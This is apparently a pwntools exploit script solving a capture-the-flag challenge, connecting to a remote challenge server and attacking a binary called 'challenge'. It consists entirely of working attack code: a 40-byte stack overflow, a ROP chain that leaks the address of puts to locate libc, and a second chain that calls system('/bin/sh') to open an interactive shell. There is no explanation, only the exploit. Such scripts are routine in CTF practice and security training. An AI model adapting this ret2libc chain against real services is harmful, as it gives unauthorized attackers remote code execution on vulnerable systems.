from pwn import *



exe = ELF('./challenge')
libc = ELF('./libc-2.31.so')
rop = ROP([exe, libc])

context.arch = 'amd64'
context.terminal = ['tmux', 'splitw', '-f', '-h']
context.binary = exe

# Connect to the instance
conn = remote('chal.fallctf.com', 6006)
# conn = remote('localhost', 1337)

# Use process() for local challenge files.
# conn = process('./challenge')
# conn = gdb.debug(['./challenge'], gdbscript='''
# # b *vuln
# ''')


rop.puts(exe.got['puts'])
rop.call(exe.symbols['vuln'])

exploit = flat(
    b'A' * 40,
    rop.chain()
)

conn.recvuntil(b'> ')
conn.sendline(exploit)

# print(rop.dump())
libc_leak = u64(conn.recv(6).ljust(8, b'\x00'))
libc.address = libc_leak - libc.symbols['puts']
log.info(f'libc base: {hex(libc.address)}')

rop = ROP([exe, libc])

ret = rop.find_gadget(['ret'])[0]
binsh = next(libc.search(b'/bin/sh'))

rop.raw(ret)
rop.system(binsh)

exploit = flat(
    b'A' * 40,
    rop.chain()
)

conn.recvuntil(b'> ')
conn.sendline(exploit)

conn.interactive()
